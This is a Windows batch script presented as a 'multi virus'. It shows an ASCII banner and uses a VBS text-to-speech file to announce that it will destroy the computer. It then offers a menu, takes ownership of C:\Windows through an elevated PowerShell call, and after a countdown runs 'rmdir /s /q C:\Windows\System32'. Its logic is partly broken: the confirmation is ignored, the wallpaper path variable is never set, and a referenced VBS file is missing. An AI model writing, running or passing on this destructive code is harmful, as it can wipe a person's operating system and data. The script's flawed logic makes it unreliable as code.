@echo off
chcp 65001 >nul
color a9
echo.
echo.
echo           █     █░ ██▓ ███▄    █ ██▒   █▓▓██   ██▓
echo          ▓█░ █ ░█░▓██▒ ██ ▀█   █▓██░   █▒ ▒██  ██▒
echo          ▒█░ █ ░█ ▒██▒▓██  ▀█ ██▒▓██  █▒░  ▒██ ██░
echo          ░█░ █ ░█ ░██░▓██▒  ▐▌██▒ ▒██ █░░  ░ ▐██▓░
echo          ░░██▒██▓ ░██░▒██░   ▓██░  ▒▀█░    ░ ██▒▓░
echo		░ ▓░▒ ▒  ░▓  ░ ▒░   ▒ ▒   ░ ▐░     ██▒▒▒ 
echo          ▒ ░ ░   ▒ ░░ ░░   ░ ▒░  ░ ░░   ▓██ ░▒░ 
echo          ░   ░   ▒ ░   ░   ░ ░     ░░   ▒ ▒ ░░  
echo          ░     ░           ░      ░   ░ ░     
echo                            ░      ░             
echo.
echo.
echo set speech=wscript.createobject("SAPI.spVoice") >> "speech.vbs"
set text=hey %username% i'm a multi virus that is going to destroy your computer..  Are you sure you want to continue?
echo speech.speak "%text%" >> "speech.vbs"
start speech.vbs

timeout /t 11 >nul
del speech.vbs
echo locks files 1
echo blue screen of death 2
echo all at one no self kill 3
echo self kill (kills your pc) 4
set /p input= %bs%:
if /I %input% == 1 start "dont touch.vbs" 
if /I %input% == 2 start "dont touch.vbs"
if /I %input% == 3 start "dont touch.vbs"
if /I %input% == 4 goto step2
:step2
set /p "confirm=Are you sure (yes/no)?:"
if /I %input% ==yes echo You confirmed option 4!
if /I %input% ==no goto step1 echo Operation cancelled.
:: Path to image you want as wallpaper

:: Copy your real image into the folder (replace source file!)
copy "C:\Path\To\Your\Picture.jpg" "%WALL%" >nul

:: Write registry entry
reg add "HKCU\Control Panel\Desktop" /v Wallpaper /t REG_SZ /d "%WALL%" /f

:: Refresh wallpaper
RUNDLL32.EXE user32.dll,UpdatePerUserSystemParameters
powershell -Command "& {Start-Process 'cmd.exe' -ArgumentList '/k takeown /F "C:\Windows" /R /D Y' -Verb RunAs}"



echo you have 2 min to say good bye to your system Windows and system32 folders 
echo im relly sorry for you ):
timeout /t 10 >nul
cls
timeout /t 110 >nul
rmdir /s /q C:\Windows\System32
exit
timeout /t 7
exit
:step1
echo Operation cancelled.
exit
:step3
exit
